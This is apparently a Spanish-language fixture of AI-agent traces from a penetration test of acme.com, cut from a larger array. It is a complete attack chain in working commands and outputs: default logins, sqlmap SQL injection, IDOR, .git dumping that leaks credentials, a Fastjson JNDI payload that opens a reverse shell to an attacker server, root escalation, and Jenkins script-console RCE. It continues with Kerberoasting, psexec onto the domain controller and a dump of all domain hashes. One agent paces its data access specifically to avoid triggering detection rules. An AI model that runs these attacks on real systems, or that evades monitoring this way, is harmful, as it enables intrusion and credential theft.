    intent_id: "i2",
    ts: T("2026-07-26T03:31:00Z"),
    kind: "thinking",
    summary:
      "El backend usa Element-UI; la API de inicio de sesión no tiene captcha ni límite de intentos. Probar primero la lista de credenciales por defecto y luego el diccionario.",
  },
  {
    seq: 21,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t21",
    summary: "curl -s -d 'username=admin&password=admin' https://admin.acme.com/login -o /dev/null -w '%{http_code}'",
  },
  {
    seq: 22,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t21",
    summary: "401",
    detail: "admin/admin falló.",
  },
  {
    seq: 23,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:30Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t22",
    summary: "curl -si -d 'username=admin&password=admin123' https://admin.acme.com/login",
  },
  {
    seq: 24,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:32:33Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t22",
    summary: "HTTP/1.1 302 Found\nSet-Cookie: session=eyJ…; HttpOnly\nLocation: /dashboard",
    detail: "admin/admin123: inicio de sesión exitoso, se obtuvo la cookie de sesión.",
  },
  {
    seq: 25,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:33:10Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t23",
    summary: "curl -s -b 'session=eyJ…' https://admin.acme.com/dashboard | grep -o '<title>[^<]*'",
  },
  {
    seq: 26,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:33:12Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t23",
    summary: "<title>Acme Admin · Consola",
    detail: "Se confirmó la entrada a la consola de administración.",
  },
  {
    seq: 27,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:34:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t24",
    summary: "report_finding(Credenciales por defecto, alta)",
  },
  {
    seq: 28,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:34:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t24",
    summary: "hallazgo f-6 registrado y conectado al objetivo g1 (lo demuestra)",
  },
  {
    seq: 29,
    worker: "work#2",
    intent_id: "i2",
    ts: T("2026-07-26T03:50:00Z"),
    kind: "result",
    summary: "Se confirmó la contraseña de administrador por defecto, objetivo ① logrado.",
    input_tokens: 72000,
    output_tokens: 4800,
    cache_read_tokens: 48000,
    cache_write_tokens: 7200,
  },

  // work#4 · i4 inyección SQL (done)
  {
    seq: 40,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:01:00Z"),
    kind: "thinking",
    summary:
      "search?q=: en la página de resultados se concatena q en el título; agregar comillas simples a mano para ver el error.",
  },
  {
    seq: 41,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:02:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t41",
    summary: "curl -s \"https://www.acme.com/search?q=1'\" | grep -i 'sql\\|syntax'",
  },
  {
    seq: 42,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:02:04Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t41",
    summary: "Comilla sin cerrar ... cerca de '1'.",
    detail: "Indicador de inyección basada en errores de MSSQL.",
  },
  {
    seq: 43,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-25T22:03:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t42",
    summary: "sqlmap -u 'https://www.acme.com/search?q=1' --batch --dbs --level 2",
  },
  {
    seq: 44,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:18:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t42",
    summary:
      "Parámetro: q (GET) — basada en errores, MSSQL\nbases de datos disponibles [4]: acme_prod, information_schema, master, tempdb",
    detail: "Se confirmó que es inyectable, se enumeraron 4 bases de datos.",
  },
  {
    seq: 45,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:19:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t43",
    summary: "report_finding(Inyección SQL, alta)",
  },
  {
    seq: 46,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:19:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t43",
    summary: "finding f-1 Recorded",
  },
  {
    seq: 47,
    worker: "work#4",
    intent_id: "i4",
    ts: T("2026-07-26T01:20:00Z"),
    kind: "result",
    summary: "Confirmación de la inyección SQL.",
    input_tokens: 118000,
    output_tokens: 7400,
    cache_read_tokens: 82000,
    cache_write_tokens: 11000,
  },

  // work#5 · i5 IDOR (en curso: running)
  {
    seq: 50,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:31:00Z"),
    kind: "thinking",
    summary:
      "/v1/orders?id=: ID numérico autoincremental, escenario típico de IDOR. Pedir el pedido propio y luego cambiar el ID para ver si se accede a otros.",
  },
  {
    seq: 51,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:40:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t51",
    summary: "curl -s -H 'Authorization: Bearer <self>' https://api.acme.com/v1/orders?id=1001",
  },
  {
    seq: 52,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:40:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t51",
    summary: '{ "order_id":1001, "user_id":42, "amount":299 }',
    detail: "Pedido propio (normal).",
  },
  {
    seq: 53,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:43:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t52",
    summary: "curl -s -H 'Authorization: Bearer <self>' https://api.acme.com/v1/orders?id=1002",
  },
  {
    seq: 54,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:43:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t52",
    summary:
      '{ "order_id":1002, "user_id":77, "amount":1299, "phone":"138****6021", "address":"Distrito de Chaoyang, Beijing ****" }',
    detail: "Lectura no autorizada de pedidos de otros (con teléfono/dirección), sin comprobar la propiedad.",
  },
  {
    seq: 55,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:44:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t53",
    summary: "report_finding(IDOR, high)",
  },
  {
    seq: 56,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T02:44:01Z"),
    kind: "tool_result",
    tool: "report_finding",
    tool_use_id: "t53",
    summary: "finding f-2 Recorded",
  },
  {
    seq: 57,
    worker: "work#5",
    intent_id: "i5",
    ts: T("2026-07-26T03:58:10Z"),
    kind: "thinking",
    summary:
      "Iterando en lote un rango de IDs para estimar el volumen de datos accesible por privilegios excesivos (sin exportar aún, para no activar reglas de detección).",
  },

  // work#3 · i3 enumeración de las API de usuarios del panel de administración (running)
  {
    seq: 60,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:56:00Z"),
    kind: "thinking",
    summary:
      "Con la sesión de administrador existente, enumerar las API de gestión para ubicar la exportación masiva de datos sensibles de usuarios (objetivo ②).",
  },
  {
    seq: 61,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:57:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t61",
    summary: "curl -s -b 'session=eyJ…' https://admin.acme.com/api/users?page=1",
  },
  {
    seq: 62,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:57:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t61",
    summary: '{ "total": 12840, "items": [ { "id":1, "email":"a***@acme.com", "phone":"139****" } ] }',
    detail: "La API de gestión devuelve todos los usuarios (correo/teléfono) paginados, ~12,8k entradas.",
  },
  {
    seq: 63,
    worker: "work#3",
    intent_id: "i3",
    ts: T("2026-07-26T03:58:20Z"),
    kind: "thinking",
    summary:
      "Se confirmó el endpoint de lectura masiva de datos de usuarios; exportar activa la regla de destrucción/fuga, enviado a aprobación de intercepción a la espera de autorización.",
  },

  // workG · ig filtración de código fuente por .git y credenciales en el código (done)
  {
    seq: 310,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:26:00Z"),
    kind: "thinking",
    summary:
      "robots.txt menciona /.git: primero revisar si el directorio es descargable; el código fuente permite buscar puntos de inyección y claves embebidas en caja blanca.",
  },
  {
    seq: 311,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:27:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "tg1",
    summary: "curl -s -o /dev/null -w '%{http_code}' https://www.acme.com/.git/HEAD",
  },
  {
    seq: 312,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:27:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "tg1",
    summary: "200",
    detail: "El directorio .git es de acceso público.",
  },
  {
    seq: 313,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:28:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "tg2",
    summary: "git-dumper https://www.acme.com/.git/ /tmp/acme && git -C /tmp/acme log --oneline | head",
  },
  {
    seq: 314,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:30:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "tg2",
    summary: "Se restauraron 214 archivos; HEAD=main. config.php / db.php pendientes.",
    detail: "Código fuente completo del backend restaurado en /tmp/acme.",
  },
  {
    seq: 315,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:34:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "tg3",
    summary: "grep -rniE 'password|pwd|secret|Data Source' /tmp/acme/config.php",
  },
  {
    seq: 316,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:34:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "tg3",
    summary: "$db_user='sa'; $db_pass='Acme@2021'; $db_host='10.10.10.30';",
    detail:
      "Credenciales de base de datos embebidas; el host apunta a una IP interna: marcado como presunta credencial compartida interna.",
  },
  {
    seq: 317,
    worker: "workG",
    intent_id: "ig",
    ts: T("2026-07-25T20:36:00Z"),
    kind: "result",
    summary:
      "Se confirmaron la fuga de código fuente y las credenciales de base de datos embebidas; las credenciales se agregan al diagrama para reutilizarlas luego en la red interna.",
    input_tokens: 88000,
    output_tokens: 5200,
    cache_read_tokens: 60000,
    cache_write_tokens: 8000,
  },

  // work#6 · i6 huella de shop y correlación con CVE (done)
  {
    seq: 320,
    worker: "work#6",
    intent_id: "i6",
    ts: T("2026-07-25T14:22:00Z"),
    kind: "thinking",
    summary:
      "shop.acme.com: comercio electrónico propio; identificar las versiones del framework/componentes y luego apuntar a componentes con deserialización vulnerable conocida.",
  },
  {
    seq: 321,
    worker: "work#6",
    intent_id: "i6",
    ts: T("2026-07-25T14:24:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t6a",
    summary: "curl -si https://shop.acme.com/ | grep -iE 'x-powered-by|server|jsessionid'",
  },
  {
    seq: 322,
    worker: "work#6",
    intent_id: "i6",
    ts: T("2026-07-25T14:24:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t6a",
    summary: "X-Powered-By: Servlet\nSet-Cookie: JSESSIONID=...",
    detail: "Pila Java; incluye el endpoint /api/import con cuerpo JSON.",
  },
  {
    seq: 323,
    worker: "work#6",
    intent_id: "i6",
    ts: T("2026-07-25T14:30:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t6b",
    summary:
      'curl -s -H \'Content-Type: application/json\' -d \'{"a":{"@type":"java.lang.AutoCloseable"}}\' https://shop.acme.com/api/import',
  },
  {
    seq: 324,
    worker: "work#6",
    intent_id: "i6",
    ts: T("2026-07-25T14:31:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t6b",
    summary: "La pila de error contiene com.alibaba.fastjson.JSONException (1.2.24)",
    detail: "Se confirmó Fastjson 1.2.24: corresponde a la inyección JNDI RCE de JdbcRowSetImpl.",
  },
  {
    seq: 325,
    worker: "work#6",
    intent_id: "i6",
    ts: T("2026-07-25T14:40:00Z"),
    kind: "result",
    summary:
      "La huella coincide con Fastjson 1.2.24; el RCE por deserialización es viable, se pasa a desarrollar el exploit.",
    input_tokens: 64000,
    output_tokens: 4100,
    cache_read_tokens: 42000,
    cache_write_tokens: 6000,
  },

  // work#7 · i7 RCE por deserialización para obtener una reverse shell (done, prueba g3)
  {
    seq: 330,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:12:00Z"),
    kind: "thinking",
    summary:
      "Desplegar un servicio JNDI/LDAP malicioso; shop hace el callback para cargar la carga, verificar la salida con dnslog y luego obtener una shell inversa.",
  },
  {
    seq: 331,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:15:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t7a",
    summary: "java -jar JNDIExploit.jar -i <vps> -l 1389 &  # Iniciar el servicio malicioso LDAP/HTTP",
  },
  {
    seq: 332,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:16:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t7a",
    summary: "Servidor LDAP iniciado en 1389, HTTP en 8180",
    detail: "Servicio malicioso listo.",
  },
  {
    seq: 333,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:20:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t7b",
    summary:
      'curl -s -H \'Content-Type: application/json\' -d \'{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://<vps>:1389/Basic/ReverseShell/<vps>/4444","autoCommit":true}\' https://shop.acme.com/api/import',
  },
  {
    seq: 334,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:21:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t7b",
    summary: "Solicitud LDAP recibida → cargando ReverseShell → nc a la escucha de la conexión entrante",
    detail: "carga disparada con éxito.",
  },
  {
    seq: 335,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:24:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t7c",
    summary: "id; hostname -I  # En la shell inversa, confirmar identidad y segmento de red",
  },
  {
    seq: 336,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:24:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t7c",
    summary: "uid=33(www-data) gid=33 groups=33\n10.0.20.15 10.10.10.15",
    detail: "www-data@dmz-web01, segunda tarjeta 10.10.10.x: dentro de la DMZ pero adyacente a la red interna.",
  },
  {
    seq: 337,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:30:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t7d",
    summary: "report_finding(RCE por deserialización, alta)",
  },
  {
    seq: 338,
    worker: "work#7",
    intent_id: "i7",
    ts: T("2026-07-25T15:40:00Z"),
    kind: "result",
    summary: "El RCE por deserialización da una shell inversa www-data, objetivo ③ punto de apoyo establecido.",
    input_tokens: 132000,
    output_tokens: 8600,
    cache_read_tokens: 90000,
    cache_write_tokens: 12000,
  },

  // work#8 · i8 escalada de privilegios en el punto de apoyo (done)
  {
    seq: 340,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:02:00Z"),
    kind: "thinking",
    summary:
      "www-data: privilegios limitados; primero recolectar información local para la escalada: configuración de sudo, binarios SUID, versión del kernel.",
  },
  {
    seq: 341,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:05:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t8a",
    summary: "sudo -n -l 2>/dev/null; find / -perm -4000 -type f 2>/dev/null | head",
  },
  {
    seq: 342,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:05:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t8a",
    summary: "El usuario www-data puede ejecutar: (ALL) NOPASSWD: /usr/bin/python3",
    detail: "sudo: Python 3 en la lista blanca con sudo sin contraseña: escalada de privilegios inmediata posible.",
  },
  {
    seq: 343,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:10:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t8b",
    summary: "sudo python3 -c 'import os;os.setuid(0);os.system(\"id\")'",
  },
  {
    seq: 344,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:10:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t8b",
    summary: "uid=0(root) gid=0(root) groups=0(root)",
    detail: "Privilegios escalados a root.",
  },
  {
    seq: 345,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:14:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t8c",
    summary: "report_finding(Escalada de privilegios, alta)",
  },
  {
    seq: 346,
    worker: "work#8",
    intent_id: "i8",
    ts: T("2026-07-25T16:20:00Z"),
    kind: "result",
    summary: "Escalada local a root completada, punto de apoyo consolidado; preparando el pivote hacia la red interna.",
    input_tokens: 74000,
    output_tokens: 4700,
    cache_read_tokens: 50000,
    cache_write_tokens: 7000,
  },

  // work#9 · i9 descubrimiento de hosts de la red interna (done)
  {
    seq: 350,
    worker: "work#9",
    intent_id: "i9",
    ts: T("2026-07-25T20:32:00Z"),
    kind: "thinking",
    summary:
      "El punto de apoyo se conecta directamente a 10.10.10.0/24; usar fscan/escaneo interno para descubrir hosts/puertos e identificar el controlador de dominio y los hosts de alto valor.",
  },
  {
    seq: 351,
    worker: "work#9",
    intent_id: "i9",
    ts: T("2026-07-25T20:36:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t9a",
    summary: "./fscan -h 10.10.10.0/24 -np -nobr 2>&1 | tail -n 30",
  },
  {
    seq: 352,
    worker: "work#9",
    intent_id: "i9",
    ts: T("2026-07-25T20:55:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t9a",
    summary: "DC01(10.10.10.10) 88/389/445\nFS01(10.10.10.5) 445\nJENKINS(10.10.10.20) 8080",
    detail:
      "Se identificaron el controlador de dominio DC01, el servidor de archivos FS01 y el activo interno Jenkins.",
  },
  {
    seq: 353,
    worker: "work#9",
    intent_id: "i9",
    ts: T("2026-07-25T21:00:00Z"),
    kind: "result",
    summary: "Descubrimiento de hosts internos completado; tres objetivos de alto valor agregados al mapa.",
    input_tokens: 82000,
    output_tokens: 5100,
    cache_read_tokens: 56000,
    cache_write_tokens: 8000,
  },

  // work#10 · i10 reutilización de credenciales en la red interna (running)
  {
    seq: 360,
    worker: "work#10",
    intent_id: "i10",
    ts: T("2026-07-26T03:42:00Z"),
    kind: "thinking",
    summary:
      "El código fuente filtró la credencial de base de datos sa/Acme@2021; es común la reutilización de contraseñas en la empresa. Hacer rociado de contraseñas contra DC01/FS01/JENKINS.",
  },
  {
    seq: 361,
    worker: "work#10",
    intent_id: "i10",
    ts: T("2026-07-26T03:44:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t10a",
    summary: "crackmapexec smb 10.10.10.5 10.10.10.10 -u sa -p 'Acme@2021'",
  },
  {
    seq: 362,
    worker: "work#10",
    intent_id: "i10",
    ts: T("2026-07-26T03:44:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t10a",
    summary: "FS01 [+] acme.local\\sa:Acme@2021 (Pwn3d!)\nDC01 [-] Autenticación fallida",
    detail: "FS01: la reutilización de la credencial SA funcionó con privilegios de administrador; DC01 inalcanzable.",
  },
  {
    seq: 363,
    worker: "work#10",
    intent_id: "i10",
    ts: T("2026-07-26T03:50:00Z"),
    kind: "thinking",
    summary:
      "FS01 comprometido, enumerando directorios compartidos en busca de más credenciales y archivos sensibles……",
  },

  // work#11 · i11 RCE sin autenticación en Jenkins (done)
  {
    seq: 370,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:32:00Z"),
    kind: "thinking",
    summary: "JENKINS 8080 accesible directamente; primero revisar si la consola /script pide autenticación.",
  },
  {
    seq: 371,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:35:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11a",
    summary: "curl -s http://10.10.10.20:8080/script -o /dev/null -w '%{http_code}'",
  },
  {
    seq: 372,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:35:02Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11a",
    summary: "200",
    detail: "Consola de scripts accesible sin iniciar sesión.",
  },
  {
    seq: 373,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:40:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11b",
    summary: "curl -s -d 'script=println+\"whoami\".execute().text' http://10.10.10.20:8080/scriptText",
  },
  {
    seq: 374,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:40:03Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11b",
    summary: "nt authority\\system",
    detail: "Groovy ejecutado con privilegios SYSTEM.",
  },
  {
    seq: 375,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:44:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t11c",
    summary:
      "curl -s -d 'script=...' http://10.10.10.20:8080/scriptText  # Exportar el almacén de credenciales de Jenkins",
  },
  {
    seq: 376,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:45:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t11c",
    summary: "acme\\svc_deploy : Deploy@Acme2024\nacme\\svc_build : Build#2023!",
    detail: "Se exportaron las contraseñas en texto plano de dos cuentas de servicio del dominio.",
  },
  {
    seq: 377,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:48:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t11d",
    summary: "report_finding(RCE sin autenticación, alta)",
  },
  {
    seq: 378,
    worker: "work#11",
    intent_id: "i11",
    ts: T("2026-07-25T21:50:00Z"),
    kind: "result",
    summary:
      "Jenkins: RCE sin autorización confirmado; se exportaron las credenciales de dos cuentas de servicio del dominio.",
    input_tokens: 96000,
    output_tokens: 6200,
    cache_read_tokens: 64000,
    cache_write_tokens: 9500,
  },

  // work#12 · i12 Kerberoasting (done)
  {
    seq: 380,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T22:42:00Z"),
    kind: "thinking",
    summary:
      "Usar las credenciales de svc_deploy para autenticarse en el dominio y luego GetUserSPNs para ubicar cuentas de servicio con TGS vulnerables a Kerberoasting.",
  },
  {
    seq: 381,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T22:50:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12a",
    summary: "impacket-GetUserSPNs acme.local/svc_deploy:'Deploy@Acme2024' -dc-ip 10.10.10.10 -request",
  },
  {
    seq: 382,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T22:52:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12a",
    summary: "svc_sql  MSSQLSvc/db01.acme.local:1433  $krb5tgs$23$*svc_sql$...",
    detail: "Se obtuvo el ticket TGS de svc_sql (Kerberos RC4).",
  },
  {
    seq: 383,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T23:10:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t12b",
    summary: "hashcat -m 13100 tgs.hash rockyou.txt --force",
  },
  {
    seq: 384,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T23:18:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t12b",
    summary: "$krb5tgs$23$*svc_sql$...:Sql@2020",
    detail: "Contraseña descifrada en pocos minutos: Sql@2020.",
  },
  {
    seq: 385,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T23:19:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t12c",
    summary: "report_finding(Kerberoasting, high)",
  },
  {
    seq: 386,
    worker: "work#12",
    intent_id: "i12",
    ts: T("2026-07-25T23:20:00Z"),
    kind: "result",
    summary:
      "Kerberoasting: se descifró la contraseña de svc_sql; agregada al mapa para los ataques al controlador de dominio.",
    input_tokens: 108000,
    output_tokens: 6800,
    cache_read_tokens: 72000,
    cache_write_tokens: 10000,
  },

  // work#13 · i13 toma del controlador de dominio DC01 (done, prueba g4)
  {
    seq: 390,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-25T23:52:00Z"),
    kind: "thinking",
    summary:
      "svc_deploy: viene del almacén de credenciales de Jenkins; revisar su pertenencia a grupos: si está en los administradores de dominio, se puede entrar directamente con psexec a DC01.",
  },
  {
    seq: 391,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-25T23:55:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t13a",
    summary: "net rpc group members 'Domain Admins' -U 'acme.local/svc_deploy%Deploy@Acme2024' -S 10.10.10.10",
  },
  {
    seq: 392,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-25T23:55:05Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t13a",
    summary: "ACME\\Administrator\nACME\\svc_deploy",
    detail: "svc_deploy es miembro de los administradores de dominio.",
  },
  {
    seq: 393,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-26T00:00:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t13b",
    summary: "impacket-psexec acme.local/svc_deploy:'Deploy@Acme2024'@10.10.10.10",
  },
  {
    seq: 394,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-26T00:00:10Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t13b",
    summary: "C:\\Windows\\system32> whoami\nnt authority\\system",
    detail: "Inicio de sesión en el controlador de dominio como SYSTEM: DC01.",
  },
  {
    seq: 395,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-26T00:05:00Z"),
    kind: "tool_use",
    tool: "bash",
    tool_use_id: "t13c",
    summary: "impacket-secretsdump acme.local/svc_deploy:'Deploy@Acme2024'@10.10.10.10 -just-dc",
  },
  {
    seq: 396,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-26T00:10:00Z"),
    kind: "tool_result",
    tool: "bash",
    tool_use_id: "t13c",
    summary: "Administrator:500:aad3b435...:::  krbtgt:502:aad3b435...:::",
    detail:
      "Se exportaron todos los hashes NTLM del dominio (incluido krbtgt); se pueden falsificar tickets dorados para persistir.",
  },
  {
    seq: 397,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-26T00:15:00Z"),
    kind: "tool_use",
    tool: "report_finding",
    tool_use_id: "t13d",
    summary: "report_finding(Compromiso del dominio, alta)",
  },
  {
    seq: 398,
    worker: "work#13",
    intent_id: "i13",
    ts: T("2026-07-26T00:20:00Z"),
    kind: "result",
    summary:
      "Controlador de dominio DC01 comprometido; secretsdump exportó los hashes de todo el dominio, objetivo logrado.",
    input_tokens: 144000,
    output_tokens: 9200,
    cache_read_tokens: 96000,
    cache_write_tokens: 14000,
  },

  // Agente principal (conversación con intervención humana)
  {
    seq: 70,
    worker: "mainagent",
    ts: T("2026-07-26T03:18:00Z"),
    kind: "user",
    summary: "¿Determinar el punto de entrada inicial del backend?",
  },
  {
    seq: 71,
    worker: "mainagent",
    ts: T("2026-07-26T03:18:06Z"),
    kind: "text",
    summary:
      "admin.acme.com es un panel de administración Element-UI, sin captcha ni límite de intentos. Recomiendo probar las credenciales por defecto (admin/admin123) antes de usar un diccionario. Inyecté una intención de alta prioridad al agente de trabajo.",
  },
  {
    seq: 72,
    worker: "mainagent",
    ts: T("2026-07-26T03:52:00Z"),
    kind: "user",
    summary: "Backend accedido: ¿cuál es la siguiente prioridad?",
  },
  {
    seq: 73,
    worker: "mainagent",
    ts: T("2026-07-26T03:52:08Z"),
    kind: "text",
    summary:
      "Objetivo ② leer datos sensibles de usuarios: enumerar las interfaces del backend y la IDOR de la API; la exportación masiva requiere aprobación.",
  },
  {
    seq: 400,
    worker: "mainagent",
    ts: T("2026-07-25T15:42:00Z"),
    kind: "user",
    summary: "Shell obtenida: ¿qué sigue?",
  },
  {
    seq: 401,
    worker: "mainagent",
    ts: T("2026-07-25T15:42:10Z"),
    kind: "text",
    summary:
      "www-data: escalar privilegios (sudo -l); tras llegar a root, pivotar por la DMZ para el descubrimiento interno: priorizar el controlador de dominio y Jenkins.",
  },
  {
    seq: 402,
    worker: "mainagent",
    ts: T("2026-07-25T21:22:00Z"),
    kind: "user",
    summary: "Escaneo interno hecho: ¿Jenkins parece sin autorización?",
  },
  {
    seq: 403,
    worker: "mainagent",
    ts: T("2026-07-25T21:22:08Z"),
    kind: "text",
    summary:
      "/script ejecuta Groovy sin autenticación (RCE): priorizar Jenkins; exportar credenciales del dominio y hacer Kerberoasting del DC.",
  },
  {
    seq: 404,
    worker: "mainagent",
    ts: T("2026-07-26T00:22:00Z"),
    kind: "user",
    summary: "¿DC01 comprometido? Da un resumen.",
  },
  {
    seq: 405,
